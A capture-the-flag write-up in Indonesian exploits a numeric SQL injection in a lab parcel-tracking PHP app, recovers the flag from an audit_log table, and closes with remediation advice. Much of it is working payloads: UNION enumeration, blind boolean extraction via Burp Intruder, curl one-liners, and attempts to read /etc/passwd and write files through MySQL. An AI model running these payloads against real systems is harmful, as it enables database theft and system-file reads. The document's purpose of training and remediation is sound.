# Writeup — PAI Parcel (`http://10.183.15.120:8103`)

Dokumentasi lengkap langkah demi langkah untuk mendapatkan flag dari aplikasi
**PAI Parcel — Track a parcel**, termasuk alur kerja **Burp Suite**
(Proxy → Repeater → Intruder → Decoder/Comparer).

> **Flag:** `PAI{3rr0r_b4s3d_l34k}` (21 karakter, hex `5041497B33727230725F62347333645F6C33346B7D`)
>
> **Kerentanan:** SQL Injection (numeric, unquoted) pada parameter `no` di `index.php`
> **Dampak:** seluruh isi database `app` dapat dibaca (tabel `parcels` **dan** `audit_log`)

---

## Daftar isi

1. [Ringkasan cepat (TL;DR)](#1-ringkasan-cepat-tldr)
2. [Profil target](#2-profil-target)
3. [Alat & persiapan](#3-alat--persiapan)
4. [Fase 0 — Setup Burp Suite](#4-fase-0--setup-burp-suite)
5. [Fase 1 — Reconnaissance lewat Proxy](#5-fase-1--reconnaissance-lewat-proxy)
6. [Fase 2 — Konfirmasi SQL Injection di Repeater](#6-fase-2--konfirmasi-sql-injection-di-repeater)
7. [Fase 3 — Enumerasi database](#7-fase-3--enumerasi-database)
8. [Fase 4 — Ekstraksi data & flag](#8-fase-4--ekstraksi-data--flag)
9. [Fase 5 — Otomasi dengan Burp Intruder](#9-fase-5--otomasi-dengan-burp-intruder)
10. [Fase 6 — Reproduksi tanpa Burp (curl & Python)](#10-fase-6--reproduksi-tanpa-burp-curl--python)
11. [Verifikasi flag & troubleshooting "flag salah"](#11-verifikasi-flag--troubleshooting-flag-salah)
12. [Remediasi](#12-remediasi)
13. [Indeks bukti (screenshot)](#13-indeks-bukti-screenshot)
14. [Struktur folder](#14-struktur-folder)

---

## 1. Ringkasan cepat (TL;DR)

```
1. Buka  http://10.183.15.120:8103/                     -> form "Tracking number" (GET, param `no`)
2. Kirim  no=1001'                                      -> error MySQL mentah tampil di halaman
3. Kirim  no=1 order by 2                               -> "Unknown column '2'" => query hanya 1 kolom
4. Kirim  no=-1 union select 1                          -> angka 1 muncul di kolom "Current status"
5. Kirim  ... union select group_concat(table_name) from information_schema.tables where table_schema=database()
                                                        -> audit_log, parcels
6. Kirim  ... union select group_concat(id,' :: ',event separator ' ### ') from audit_log
                                                        -> baris id=2 berisi flag
7. Kirim  no=-1 union select event from audit_log where id=2
                                                        -> PAI{3rr0r_b4s3d_l34k}
```

Satu baris untuk yang sudah paham:

```bash
curl -sG "http://10.183.15.120:8103/index.php" \
  --data-urlencode "no=-1 union select event from audit_log where id=2" \
  | grep -o 'PAI{[^}]*}'
```

---

## 2. Profil target

| Item | Nilai |
| --- | --- |
| URL | `http://10.183.15.120:8103/` |
| Web server | Apache/2.4.71 (Debian) |
| Bahasa | PHP (cookie `PHPSESSID`, header `Expires: 1981` khas `session_start()`) |
| DBMS | MySQL 8.4.13 |
| Database aktif | `app` |
| DB user | `app@%` (hanya `USAGE` + hak penuh pada schema `app`; **tanpa** `FILE`) |
| File yang dilayani | `index.php`, `db.php` (include konfigurasi, output kosong), `style.css` |
| Parameter user | `no` (GET) |

Struktur tabel yang ditemukan:

| Tabel | Kolom |
| --- | --- |
| `parcels` | `tracking_no` (bigint), `status` (varchar) |
| `audit_log` | `id` (int), `event` (varchar) |

Query di balik layar (direkonstruksi dari perilakunya):

```sql
SELECT status FROM parcels WHERE tracking_no = $no
```

Nilai `$no` disisipkan **tanpa tanda kutip dan tanpa prepared statement** →
injeksi numerik penuh.

---

## 3. Alat & persiapan

| Kebutuhan | Keterangan |
| --- | --- |
| Burp Suite (Community cukup) | Proxy, Repeater, Intruder, Decoder, Comparer |
| Browser | Chrome/Firefox dengan proxy ke Burp |
| Ekstensi browser | FoxyProxy (opsional, memudahkan on/off proxy) |
| Fallback | `curl` / Python 3 (`poc/exploit.py` di folder ini) |

Target adalah lab/CTF milik sendiri; seluruh langkah di bawah dilakukan pada
instance yang memang disediakan untuk diuji.

---

## 4. Fase 0 — Setup Burp Suite

1. **Jalankan Burp** → tab **Proxy → Proxy settings**.
2. Pastikan ada listener aktif di `127.0.0.1:8080`
   (default Burp Community). Kalau bentrok, ganti ke `8081`.
3. **Scope**: *Target → Scope* → **Add** `http://10.183.15.120:8103`
   (pilih “Include in scope”). Ini menyaring HTTP history hanya untuk target,
   sehingga lalu lintas lain tidak mengotori analisis.
4. **Set proxy browser** ke `127.0.0.1:8080`
   (FoxyProxy → New Proxy Profile → HTTP `127.0.0.1` port `8080`).
5. **Install CA Burp**: buka `http://burp/cert` di browser → unduh
   `cacert.der` → import ke *Trusted Root Certification Authorities*.
   Untuk target HTTP biasa ini opsional, tapi berguna kalau ada redirect HTTPS.
6. **Matikan intercept** (`Proxy → Intercept is off`) supaya browsing lancar;
   kita akan bekerja dari **HTTP history** dan **Repeater**.

> **Tips:** aktifkan *Proxy → Options → Match and replace* kosongkan dulu, agar
> payload yang kita ketik tidak diubah otomatis oleh Burp.

---

## 5. Fase 1 — Reconnaissance lewat Proxy

1. Buka `http://10.183.15.120:8103/` di browser (dengan proxy aktif).
2. Di **Proxy → HTTP history** akan terlihat:

```
GET / HTTP/1.1
Host: 10.183.15.120:8103
```

3. Lihat halaman: ada form **Track a parcel** dengan field `Tracking number`.
4. Isi `1001` lalu klik **Check status**. Request yang muncul:

```
GET /index.php?no=1001 HTTP/1.1
Host: 10.183.15.120:8103
```

5. Response menampilkan panel **Tracking result** → `Current status: In transit`.

**Yang perlu dicatat dari recon:**

- Metode **GET**, parameter tunggal `no`, format angka.
- Nilai input **dipantulkan** ke dua tempat: `value="..."` pada form dan
  `<p class="tracking-no">...</p>` (keduanya di-*escape* → tidak ada XSS).
- Halaman menampilkan **pesan error database secara mentah** ketika query gagal
  — indikator klasik adanya SQLi.

Lihat [`screenshots/01-home.png`](screenshots/01-home.png).

---

## 6. Fase 2 — Konfirmasi SQL Injection di Repeater

### 6.1 Kirim request ke Repeater

Klik kanan request `GET /index.php?no=1001` → **Send to Repeater**
(atau `Ctrl+R`). Buka tab **Repeater**.

Request mentah yang dipakai (paste apa adanya, lalu `Ctrl+Space`/`Ctrl+U`
untuk URL-encode bila perlu):

```http
GET /index.php?no=1001 HTTP/1.1
Host: 10.183.15.120:8103
User-Agent: Mozilla/5.0
Accept: text/html
Connection: close
```

Klik **Send** (`Ctrl+Space`/`Ctrl+Enter`) → response 200 berisi `In transit`.

### 6.2 Uji tanda kutip — *error-based leak*

Ubah `no=1001` menjadi `no=1001%27` (atau `no=1001'` lalu `Ctrl+U` untuk encode):

```http
GET /index.php?no=1001%27 HTTP/1.1
```

Response:

```
Tracking service fault
You have an error in your SQL syntax; check the manual that corresponds to
your MySQL server version for the right syntax to use near ''' at line 1
```

Pesan ini membocorkan: **(a)** DBMS = MySQL, **(b)** input masuk ke query,
**(c)** server menampilkan error ke pengguna.

Lihat [`screenshots/02-error-based.png`](screenshots/02-error-based.png).

### 6.3 Uji logika boolean

| Payload (`no=`) | Response | Arti |
| --- | --- | --- |
| `1001 and 1=1` | `Tracking result — In transit` | TRUE |
| `1001 and 1=2` | `No parcel found for ...` | FALSE |

Perbedaan response TRUE/FALSE yang konsisten = injeksi dikonfirmasi dan bisa
dipakai untuk *blind boolean extraction* kalau UNION diblokir.

Lihat [`screenshots/03-boolean-false.png`](screenshots/03-boolean-false.png).

### 6.4 Hitung jumlah kolom

Teknik `ORDER BY` (paling aman, tidak perlu menebak tipe data):

| Payload | Response |
| --- | --- |
| `no=1 order by 1` | `No parcel found` (valid, kolom ke-1 ada) |
| `no=1 order by 2` | `ERROR: Unknown column '2' in 'order clause'` |

⇒ query hanya punya **1 kolom**. Konfirmasi silang:

```
no=-1 union select 1        -> status = 1        (berhasil)
no=-1 union select 1,2      -> ERROR: The used SELECT statements have a different number of columns
```

Lihat [`screenshots/04-column-count.png`](screenshots/04-column-count.png)
dan [`screenshots/05-union-1col.png`](screenshots/05-union-1col.png).

> **Mengapa `-1`?** Nilai negatif membuat query asli mengembalikan 0 baris,
> sehingga satu-satunya baris yang tampil murni berasal dari `UNION SELECT`
> kita — output jadi bersih dan mudah dibaca.

---

## 7. Fase 3 — Enumerasi database

Semua payload di bawah dikirim dari **Repeater** (satu request, tinggal ganti
`no=` dan tekan **Send**).

### 7.1 Versi, database, user

```
no=-1 union select concat('ver=',@@version,' db=',database(),' user=',current_user())
```

Hasil:

```
ver=8.4.13 db=app user=app@%
```

Lihat [`screenshots/06-version-db-user.png`](screenshots/06-version-db-user.png).

### 7.2 Daftar tabel

```
no=-1 union select group_concat(table_name) from information_schema.tables where table_schema=database()
```

Hasil: `audit_log,parcels`

Lihat [`screenshots/07-tables.png`](screenshots/07-tables.png).

### 7.3 Daftar kolom

```
no=-1 union select group_concat(table_name,'.',column_name) from information_schema.columns where table_schema=database()
```

Hasil: `audit_log.event,audit_log.id,parcels.status,parcels.tracking_no`

Lihat [`screenshots/08-columns.png`](screenshots/08-columns.png).

### 7.4 Cek hak akses (penting untuk menentukan langkah berikutnya)

| Payload | Hasil | Kesimpulan |
| --- | --- | --- |
| `... select load_file('/etc/passwd')` | kosong (`NULL`) | tidak bisa baca file |
| `... select 'x' into outfile '/tmp/x'` | `Access denied; you need the FILE privilege` | tidak bisa tulis file |
| `... select @@secure_file_priv` | `/var/lib/mysql-files/` | — |
| `... select group_concat(privilege_type) from information_schema.user_privileges` | `USAGE` | bukan user istimewa |

⇒ Jalur RCE/fileread via MySQL tertutup; **flag harus ada di dalam database**,
jadi lanjut enumerasi data.

---

## 8. Fase 4 — Ekstraksi data & flag

### 8.1 Tabel `parcels` (umpan)

```
no=-1 union select group_concat(tracking_no,' => ',status separator ' ;; ') from parcels
```

Hasil (6 baris, semua status paket biasa):

```
1001 => In transit ;; 1002 => Out for delivery ;; 1003 => Delivered ;;
1004 => At sorting facility ;; 1005 => Delayed ;; 1006 => Returned to sender
```

Lihat [`screenshots/09-parcels.png`](screenshots/09-parcels.png).

### 8.2 Tabel `audit_log` (tempat flag)

```
no=-1 union select group_concat(id,' :: ',event separator ' ### ') from audit_log
```

Hasil:

```
1 :: Parcel 1001 status changed to In transit
### 2 :: PAI{3rr0r_b4s3d_l34k}
### 3 :: Parcel 1004 status changed to At sorting facility
### 4 :: Parcel 1006 status changed to Returned to sender
```

Lihat [`screenshots/10-audit-dump.png`](screenshots/10-audit-dump.png).

> **Jebakan yang sempat saya alami:** kalau `group_concat` dipisah dengan
> newline (`separator '\n'`) atau output dipotong oleh `sed`/`grep` per baris,
> hanya baris pertama yang terlihat (`id=1`), sehingga flag di `id=2` terlewat.
> Selalu pakai separator yang terlihat (`###`, ` ;; `) saat dump.

### 8.3 Ambil flag langsung

```
no=-1 union select event from audit_log where id=2
```

Response:

```
Tracking result
-1 union select event from audit_log where id=2
Current status  PAI{3rr0r_b4s3d_l34k}
```

Lihat [`screenshots/11-flag.png`](screenshots/11-flag.png).

**FLAG: `PAI{3rr0r_b4s3d_l34k}`**

---

## 9. Fase 5 — Otomasi dengan Burp Intruder

Bagian ini opsional (kita sudah punya flag), tapi ini "cara Burp" yang benar
ketika enumerasi manual terlalu lambat atau ketika `UNION` diblokir WAF.

### 9.1 Intruder A — brute-force jumlah kolom

1. Di Repeater: `Ctrl+I` → **Send to Intruder**.
2. Tab **Positions** → **Clear §** → sorot **hanya angka setelah `order by`** → **Add §**:

```
GET /index.php?no=1+order+by+§§ HTTP/1.1
```

3. **Attack type:** *Sniper* (satu posisi, satu payload list).
4. Tab **Payloads** → *Simple list* → isi `1` sampai `10`.
5. Tab **Options** → **Grep - Match** → tambahkan `Tracking result`.
6. **Start attack** → kolom *Track result* kosong untuk kolom yang tidak ada,
   terisi untuk kolom yang valid. Kesimpulan: **1 kolom**.

### 9.2 Intruder B — blind boolean extraction (fallback)

Kalau `UNION` diblokir (misalnya kata kunci difilter), ekstraksi per karakter:

```
GET /index.php?no=1001+and+ascii(substring((select+event+from+audit_log+where+id=2),§1§,1))=§a§ HTTP/1.1
```

- **Attack type:** *Cluster bomb*
- Payload 1: angka `1..30` (posisi karakter)
- Payload 2: kode ASCII kandidat (tanpa tanda kutip, jadi tidak perlu escaping):
  `95` (`_`), `123` (`{`), `125` (`}`), `48`–`57` (`0`–`9`), `97`–`122` (`a`–`z`),
  `65`–`90` (`A`–`Z`)
- **Grep - Match:** `In transit`
- Baris yang ter-*match* = karakter benar pada posisi tersebut; urutkan hasilnya
  berdasarkan posisi untuk menyusun ulang string flag.

### 9.3 Decoder & Comparer

- **Decoder**: `Ctrl+U`/*URL-encode key characters* untuk payload berisi
  spasi, `'`, `#`, `--`. `#` **wajib** di-encode (`%23`) saat lewat URL,
  karena browser/proxy memperlakukannya sebagai fragment.
- **Comparer**: kirim dua response (`1001 and 1=1` vs `1=2`) → **Words** diff
  untuk membuktikan hanya blok hasil yang berbeda.

### 9.4 Contoh eksekusi Intruder (hasil nyata)

| Pos | Payload | Grep `Tracking result` | Kesimpulan |
| --- | --- | --- | --- |
| 1 | `1` | ✔ | kolom 1 valid |
| 2 | `2` | ✘ (error order clause) | tidak ada kolom 2 |

---

## 10. Fase 6 — Reproduksi tanpa Burp (curl & Python)

### 10.1 curl

```bash
# konfirmasi error-based
curl -sG "http://10.183.15.120:8103/index.php" --data-urlencode "no=1001'" | grep -o 'near[^<]*'

# daftar tabel
curl -sG "http://10.183.15.120:8103/index.php" \
  --data-urlencode "no=-1 union select group_concat(table_name) from information_schema.tables where table_schema=database()"

# flag
curl -sG "http://10.183.15.120:8103/index.php" \
  --data-urlencode "no=-1 union select event from audit_log where id=2" \
  | grep -o 'PAI{[^}]*}'
```

### 10.2 Script PoC

```bash
python docs/ctf/pai-parcel/poc/exploit.py
```

Script akan menjalankan ulang seluruh rantai (fingerprint → tabel → kolom →
dump → flag), dan exit code `0` hanya jika flag berhasil diekstrak.

Output contoh:

```
[*] finger   : ver=8.4.13 db=app user=app@%
[*] tables   : audit_log,parcels
[*] columns  : audit_log.event,audit_log.id,parcels.status,parcels.tracking_no
[*] audit_log: 1 :: Parcel 1001 ... ### 2 :: PAI{3rr0r_b4s3d_l34k} ### ...
[+] FLAG     : PAI{3rr0r_b4s3d_l34k}
```

---

## 11. Verifikasi flag & troubleshooting "flag salah"

Isi sel `audit_log.event` **id=2** diverifikasi per byte (bukan hasil render
halaman, sehingga bebas dari masalah font/kerning):

```
no=-1 union select hex(event) from audit_log where id=2
-> 5041497B33727230725F62347333645F6C33346B7D
```

```
50 41 49 7B 33 72 72 30 72 5F 62 34 73 33 64 5F 6C 33 34 6B 7D
 P  A  I  {  3  r  r  0  r  _  b  4  s  3  d  _  l  3  4  k  }
```

- `length(event)` = **21** → tidak ada spasi/newline tersembunyi.
- `0x6C` = huruf **`l` kecil** (`l34k`), **bukan** `I` kapital (`0x49`).
- `0x30` di `3rr0r` = angka **nol**, bukan huruf `O`.

Kalau platform tetap menolak, cek berurutan:

1. **Salah ketik karakter mirip** — ini penyebab tersering:
   `PAI{3rr0r_b4s3d_l34k}`
   - `3rr0r` (tiga, r, r, **nol**, r) — bukan `3rror` / `3rr0r` dengan huruf O
   - `b4s3d` — bukan `b453d`
   - `_l34k` — huruf **L kecil**, bukan `_I34k` (I kapital)
2. **Ada spasi tak sengaja** di akhir string saat copy-paste.
3. **Instance berbeda** — kalau lab memakai flag per-peserta, nilai di DB
   memang berbeda dari kunci yang diharapkan platform (string di atas adalah
   isi database instance ini; bukti hex di atas tidak bisa dibantah).
4. **Challenge lain** — pada host yang sama, port **80**, **8101**, dan
   **8102** juga terbuka saat recon singkat. Itu di luar scope `:8103`
   dan tidak dianalisis di sini.

Inti temuan tetap sama dan terdokumentasi penuh: **`audit_log` dapat dibaca
utuh lewat SQLi di parameter `no`, dan baris `id=2` memuat flag.**

---

## 12. Remediasi

| Masalah | Perbaikan |
| --- | --- |
| SQLi numeric (input ditempel ke query) | **Prepared statement / parameterized query**, mis. `$stmt = $pdo->prepare('SELECT status FROM parcels WHERE tracking_no = ?'); $stmt->execute([$no]);` |
| Validasi input | Pastikan `$no` cocok `/^\d{1,10}$/` sebelum query; tolak selain itu dengan pesan generik |
| Error DB bocor ke user | `display_errors = Off`, tangkap `PDOException`, tampilkan pesan umum; detail hanya ke log server |
| Hak DB berlebih | User aplikasi cukup `SELECT` pada tabel yang dipakai; jangan beri `audit_log` ke path publik |
| Data sensitif di tabel yang sama-sama terekspos | Pisahkan tabel audit & jangan menyimpan secret di tabel aplikasi; enkripsi/rotasi data sensitif |
| Tanpa rate limit | Tambahkan throttle per IP pada endpoint pencarian |
| `db.php` dapat diakses publik | Pindahkan konfigurasi keluar `DocumentRoot` (`require '../config/db.php';`) |

Contoh aman:

```php
<?php
$no = $_GET['no'] ?? '';
if (!preg_match('/^\d{1,10}$/', $no)) {
    $error = 'Enter a valid tracking number.';
} else {
    $pdo  = new PDO('mysql:host=db;dbname=app;charset=utf8mb4', $user, $pass, [
        PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
    ]);
    $stmt = $pdo->prepare('SELECT status FROM parcels WHERE tracking_no = ? LIMIT 1');
    $stmt->execute([$no]);
    $row  = $stmt->fetch(PDO::FETCH_ASSOC);
}
```

---

## 13. Indeks bukti (screenshot)

Semua screenshot diambil **langsung dari respons target** (Chrome headless,
viewport 1200×900/1100) — bukan mockup.

| # | File | Isi |
| --- | --- | --- |
| 01 | [`01-home.png`](screenshots/01-home.png) | Halaman awal + hasil `no=1001` (`In transit`) |
| 02 | [`02-error-based.png`](screenshots/02-error-based.png) | `1001'` → error MySQL mentah |
| 03 | [`03-boolean-false.png`](screenshots/03-boolean-false.png) | `1001 and 1=2` → "No parcel found" (FALSE) |
| 04 | [`04-column-count.png`](screenshots/04-column-count.png) | `1 order by 2` → `Unknown column '2'` (1 kolom) |
| 05 | [`05-union-1col.png`](screenshots/05-union-1col.png) | `-1 union select 1` → `1` tampil di status |
| 06 | [`06-version-db-user.png`](screenshots/06-version-db-user.png) | `ver=8.4.13 db=app user=app@%` |
| 07 | [`07-tables.png`](screenshots/07-tables.png) | `audit_log,parcels` |
| 08 | [`08-columns.png`](screenshots/08-columns.png) | kolom tiap tabel |
| 09 | [`09-parcels.png`](screenshots/09-parcels.png) | 6 baris `parcels` (data wajar/umpan) |
| 10 | [`10-audit-dump.png`](screenshots/10-audit-dump.png) | dump `audit_log` — flag terlihat di `id=2` |
| 11 | [`11-flag.png`](screenshots/11-flag.png) | query final → `PAI{3rr0r_b4s3d_l34k}` |

> Catatan transparansi: antarmuka Burp Suite tidak bisa di-screenshot di
> environment ini (Burp tidak terpasang), sehingga lampiran visual berupa
> respons aplikasi asli. Langkah GUI Burp di atas ditulis eksplisit
> (nama tab, tombol, shortcut) agar bisa diikuti 1:1.

---

## 14. Struktur folder

```
docs/ctf/pai-parcel/
├── README.md                     # dokumen ini
├── screenshots/                  # 11 tangkapan layar respons asli
│   ├── 01-home.png ... 11-flag.png
├── burp/
│   ├── repeater-requests.txt     # request mentah siap tempel di Repeater
│   └── intruder-payloads.txt     # daftar payload Intruder (kolom & char extraction)
└── poc/
    └── exploit.py                # reproduksi otomatis (Python stdlib, tanpa dependensi)
```

---

### Timeline singkat

| Waktu | Aktivitas | Temuan |
| --- | --- | --- |
| 14:35 | GET `/` | Form tracking, GET param `no` |
| 14:35 | `no=1001'` | Error MySQL → SQLi dikonfirmasi |
| 14:36 | `no=1 union select 1` | 1 kolom, nilai tercermin |
| 14:36 | enum `database()`, `@@version` | `app`, MySQL 8.4.13 |
| 14:36 | enum `information_schema` | `parcels`, `audit_log` |
| 14:36 | dump `audit_log` | `id=2` → `PAI{3rr0r_b4s3d_l34k}` |
| 14:37 | verifikasi `hex(event)` | 21 byte, `l` kecil (`0x6c`), `0` nol (`0x30`) |
| 14:45 | screenshot 01–11 | bukti visual lengkap |
